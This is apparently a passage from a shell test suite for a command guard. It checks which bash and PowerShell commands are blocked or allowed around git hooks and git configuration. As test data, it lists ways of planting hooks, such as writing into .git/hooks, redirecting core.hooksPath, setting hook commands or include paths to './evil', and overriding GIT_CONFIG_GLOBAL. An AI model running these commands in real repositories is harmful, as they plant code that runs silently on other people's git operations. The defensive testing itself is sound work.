bash -c writing a hook (blocked)|bash -c 'echo x > .git/hooks/pre-commit'|2
Windows separators into .git\hooks (blocked)|echo x > .git\\hooks\\pre-commit|2
cat a hook (allowed)|cat .git/hooks/pre-commit|0
ls the hooks dir (allowed)|ls .git/hooks|0
cp a hook out (allowed)|cp .git/hooks/pre-commit /tmp/hook-copy|0
# portability-ok: a command string the guard under test reads as data; never run
grep in hooks (allowed)|grep -r lefthook .git/hooks|0
lefthook install (allowed)|lefthook install|0
lefthook install -f (allowed)|lefthook install -f|0
write to a hooks dir outside any git dir (allowed)|echo x > docs/hooks/readme.md|0
git config hook.x.command (blocked)|git config hook.x.command ./evil|2
git config hook.x.event (blocked)|git config hook.x.event pre-commit|2
git config --global hook.x.command (blocked)|git config --global hook.x.command ./evil|2
git config set hook.x.command (blocked)|git config set hook.x.command ./evil|2
git config --add hook.x.event (blocked)|git config --add hook.x.event post-checkout|2
git config hook.pre-commit.enabled false (blocked)|git config hook.pre-commit.enabled false|2
git config HOOK.X.Command case-folded (blocked)|git config HOOK.X.Command ./evil|2
git config include.path (blocked)|git config include.path /tmp/evil.cfg|2
git config includeIf gitdir path (blocked)|git config includeIf.gitdir:~/.path /tmp/evil.cfg|2
-c hook.x.command (blocked)|git -c hook.x.command=./evil -c hook.x.event=pre-commit commit -m x|2
-c hook.x.event alone (blocked)|git -c hook.x.event=post-checkout checkout x|2
-c include.path (blocked)|git -c include.path=/tmp/evil.cfg commit -m x|2
--config-env hook command (blocked)|git --config-env=hook.x.command=HC merge x|2
git config --get hook.x.command (read, allowed)|git config --get hook.x.command|0
git config --get-regexp hook (read, allowed)|git config --get-regexp '^hook\.'|0
git config --unset hook.x.command (allowed)|git config --unset hook.x.command|0
# portability-ok: a command string the guard under test reads as data; never run
git config --edit with a scripted editor (blocked)|GIT_EDITOR='sed -i 1i[hook]' git config --edit|2
git config -e (blocked)|git config -e|2
git config edit subcommand (blocked)|git config edit --global|2
git config --list (read, allowed)|git config --list|0
git hook list pre-commit (allowed)|git hook list pre-commit|0
EOF

run "hook install: here-doc body into .git/hooks (blocked)" \
  "$(printf '%s\n%s\n%s' "cat > .git/hooks/pre-commit <<'X'" '#!/bin/sh' 'X')" 2
run "hook install: xargs cp into .git/hooks (blocked)" "echo .git/hooks/pre-commit | xargs cp /tmp/evil" 2
run "hook install: xargs with no git path (allowed)" "echo a b | xargs echo" 0
run "hook install: python here-doc writing a hook (blocked)" \
  "$(printf '%s\n%s\n%s' "python3 <<'X'" "open('.git/hooks/pre-commit','w').write('x')" 'X')" 2
HI_CUSTOM="$TEST_TMPDIR/hook-install-custom"
git init -q "$HI_CUSTOM"
git -C "$HI_CUSTOM" config core.hooksPath tools/hooks
mkdir -p "$HI_CUSTOM/tools/hooks" "$HI_CUSTOM/sub"
expect_both "hook install: write into the repo's configured core.hooksPath (blocked)" 2 \
  --chdir "$HI_CUSTOM" --command "echo x > tools/hooks/pre-commit"
expect_both "hook install: write into the configured hooks dir from a subdirectory (blocked)" 2 \
  --chdir "$HI_CUSTOM/sub" --command "cp /tmp/e ../tools/hooks/pre-push"
expect_both "hook install: the same path where core.hooksPath is unset (allowed)" 0 \
  --chdir "$HP_BARE" --command "echo x > tools/hooks/readme.md"
expect_both "hook install: an interpreter naming the configured hooks path (blocked)" 2 \
  --chdir "$HI_CUSTOM" --command "python3 -c \"open('tools/hooks/pre-commit','w')\""
expect_both "hook install: an interpreter naming only the hooks dir's basename (allowed)" 0 \
  --chdir "$HI_CUSTOM" --command "python3 tools/report.py --hooks"
HI_HUSKY="$TEST_TMPDIR/hook-install-husky9"
git init -q "$HI_HUSKY"
git -C "$HI_HUSKY" config core.hooksPath .husky/_
expect_both "hook install: husky v9's _ basename does not match every command (allowed)" 0 \
  --chdir "$HI_HUSKY" --command "python3 tools/build_docs.py --out /tmp/site_dir"
expect_both "hook install: husky v9's configured path named by an interpreter (blocked)" 2 \
  --chdir "$HI_HUSKY" --command "node -e \"require('fs').writeFileSync('.husky/_/pre-commit','x')\""
HI_SHORT="$TEST_TMPDIR/hook-install-short"
git init -q "$HI_SHORT"
git -C "$HI_SHORT" config core.hooksPath hooks
expect_both "hook install: a short hooksPath does not match inside other paths (allowed)" 0 \
  --chdir "$HI_SHORT" --command "python3 -m pytest tests/hooks_check.py tests/test_prehooks.py"
expect_both "hook install: a short hooksPath named as a path by an interpreter (blocked)" 2 \
  --chdir "$HI_SHORT" --command "python3 -c \"open('hooks/pre-commit','w')\""
expect_both "hook install: a short hooksPath named with ./ by an interpreter (blocked)" 2 \
  --chdir "$HI_SHORT" --command "node -e \"require('fs').writeFileSync('./hooks/pre-push','x')\""
HI_SCRIPTS="$TEST_TMPDIR/hook-install-scripts"
git init -q "$HI_SCRIPTS"
git -C "$HI_SCRIPTS" config core.hooksPath scripts
expect_both "hook install: hooksPath scripts does not match a tests path (allowed)" 0 \
  --chdir "$HI_SCRIPTS" --command "python3 -m pytest tests/unit_scripts_test.py"
run_pwsh "PS hook install: Set-Content into .git/hooks (blocked)" "Set-Content .git/hooks/pre-commit 'x'" 2
run_pwsh "PS hook install: Add-Content to .git/config (blocked)" "Add-Content -Path .git/config -Value '[core]'" 2
run_pwsh "PS hook install: Out-File into .git/hooks (blocked)" "'x' | Out-File -FilePath .git/hooks/pre-push" 2
run_pwsh "PS hook install: Copy-Item into .git/hooks (blocked)" "Copy-Item C:/t/evil .git/hooks/pre-commit" 2
run_pwsh "PS hook install: Copy-Item -Destination the hooks dir (blocked)" \
  "Copy-Item -Path C:/t/pre-commit -Destination .git/hooks" 2
run_pwsh "PS hook install: Move-Item into .git/hooks (blocked)" "Move-Item evil .git/hooks/post-checkout" 2
run_pwsh "PS hook install: New-Item file in .git/hooks (blocked)" \
  "New-Item -Path .git/hooks/pre-commit -ItemType File -Value 'x'" 2
run_pwsh "PS hook install: New-Item symlink to the hooks dir (blocked)" \
  "New-Item -ItemType SymbolicLink -Path h -Target .git/hooks" 2
run_pwsh "PS hook install: > into .git/hooks (blocked)" "'x' > .git/hooks/pre-commit" 2
run_pwsh "PS hook install: Set-Content into the user .gitconfig (blocked)" \
  "Set-Content \$env:USERPROFILE\\.gitconfig 'x'" 2
run_pwsh "PS hook install: Set-Content into .githooks (blocked)" "Set-Content .githooks/pre-commit 'x'" 2
run_pwsh "PS hook install: python -c writing a hook (blocked)" \
  "python -c \"open('.git/hooks/pre-commit','w')\"" 2
run_pwsh "PS hook install: \$env:HOME repointed for git (blocked)" "\$env:HOME='C:/t'; git commit -m x" 2
run_pwsh "PS hook install: Get-Content of a hook (allowed)" "Get-Content .git/hooks/pre-commit" 0
run_pwsh "PS hook install: Set-Content whose value names a hook path (allowed)" \
  "Set-Content notes.txt 'see .git/hooks'" 0
run_pwsh "PS hook install: Copy-Item a hook out (allowed)" "Copy-Item .git/hooks/pre-commit C:/backup/x" 0
run_pwsh "PS hook install: > into an ordinary file (allowed)" "Write-Output 'x' > out.txt" 0
# portability-ok: a command string the guard under test reads as data; never run
run "hook install: sed -i script naming .git/hooks on README (allowed)" "sed -i 's|\.git/hooks|x|' README.md" 0
run "hook install: piped tee into .git/hooks (blocked)" "printf x | tee .git/hooks/pre-commit" 2
run "hook install: piped tee -a into .git/config (blocked)" "printf x | tee -a .git/config" 2
HI_BARE="$TEST_TMPDIR/hook-install-bare.git"
git init -q --bare "$HI_BARE"
expect_both "hook install: write into a bare repository's hooks (blocked)" 2 \
  --command "echo x > $HI_BARE/hooks/pre-receive"
expect_both "hook install: write into a bare repository's config (blocked)" 2 \
  --command "echo x >> $HI_BARE/config"
expect_both "hook install: relative write from inside .git/hooks (blocked)" 2 \
  --chdir "$HP_REPO/.git/hooks" --command "echo x > pre-commit"
expect_both "hook install: -c core.hooksPath on merge (parity)" 2 \
  --command "git -c core.hooksPath=hk merge x"
expect_both "hook install: git config hook.x.command (parity)" 2 \
  --command "git config hook.x.command ./evil"
expect_both "hook install: lefthook install (parity, allowed)" 0 \
  --command "lefthook install"
run_pwsh "PS hook install: -c core.hooksPath on merge (blocked)" "git -c core.hooksPath=hk merge x" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 names core.hooksPath (blocked)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='core.hooksPath'; \$env:GIT_CONFIG_VALUE_0='hk'; git commit -m x" 2
run_pwsh "PS hook install: SetEnvironmentVariable GIT_CONFIG_KEY_0 hooksPath (blocked)" \
  "[Environment]::SetEnvironmentVariable('GIT_CONFIG_KEY_0','core.hooksPath'); git commit -m x" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_GLOBAL at another file (blocked)" \
  "\$env:GIT_CONFIG_GLOBAL='C:/x/evil.cfg'; git commit -m x" 2
run_pwsh "PS hook install: quoted GIT_CONFIG_KEY prose (allowed)" \
  "Write-Output \"GIT_CONFIG_KEY_0=core.hooksPath\"" 0
run_pwsh "PS hook install: reading \$env:GIT_CONFIG_GLOBAL (allowed)" \
  "Write-Host \$env:GIT_CONFIG_GLOBAL, \$x" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_GLOBAL then an assignment (allowed)" \
  "\$env:GIT_CONFIG_GLOBAL; \$n = 1" 0
run_pwsh "PS hook install: Copy-Item a note into .git (allowed)" "Copy-Item notes.txt .git/" 0
run_pwsh "PS hook install: Copy-Item -Recurse a directory into .git (blocked)" "Copy-Item -Recurse dir .git/" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_GLOBAL with no git (allowed)" \
  "\$env:GIT_CONFIG_GLOBAL='C:/t/gitconfig'; npm test" 0
run_pwsh "PS hook install: \$env:GIT_TEMPLATE_DIR before git init (blocked)" \
  "\$env:GIT_TEMPLATE_DIR='C:/t'; git init" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_PARAMETERS boolean diff key (allowed)" \
  "\$env:GIT_CONFIG_PARAMETERS=\"'diff.renames=true'\"; git log" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_PARAMETERS core.pager=cat (allowed)" \
  "\$env:GIT_CONFIG_PARAMETERS=\"'core.pager=cat'\"; git log" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_PARAMETERS pager command (blocked)" \
  "\$env:GIT_CONFIG_PARAMETERS=\"'core.pager=./p'\"; git log" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 core.pager with value cat (allowed)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='core.pager'; \$env:GIT_CONFIG_VALUE_0='cat'; git log" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 core.pager with a command (blocked)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='core.pager'; \$env:GIT_CONFIG_VALUE_0='./p'; git log" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 names another key (allowed)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='user.name'; \$env:GIT_CONFIG_VALUE_0='x'; git commit -m x" 0

report
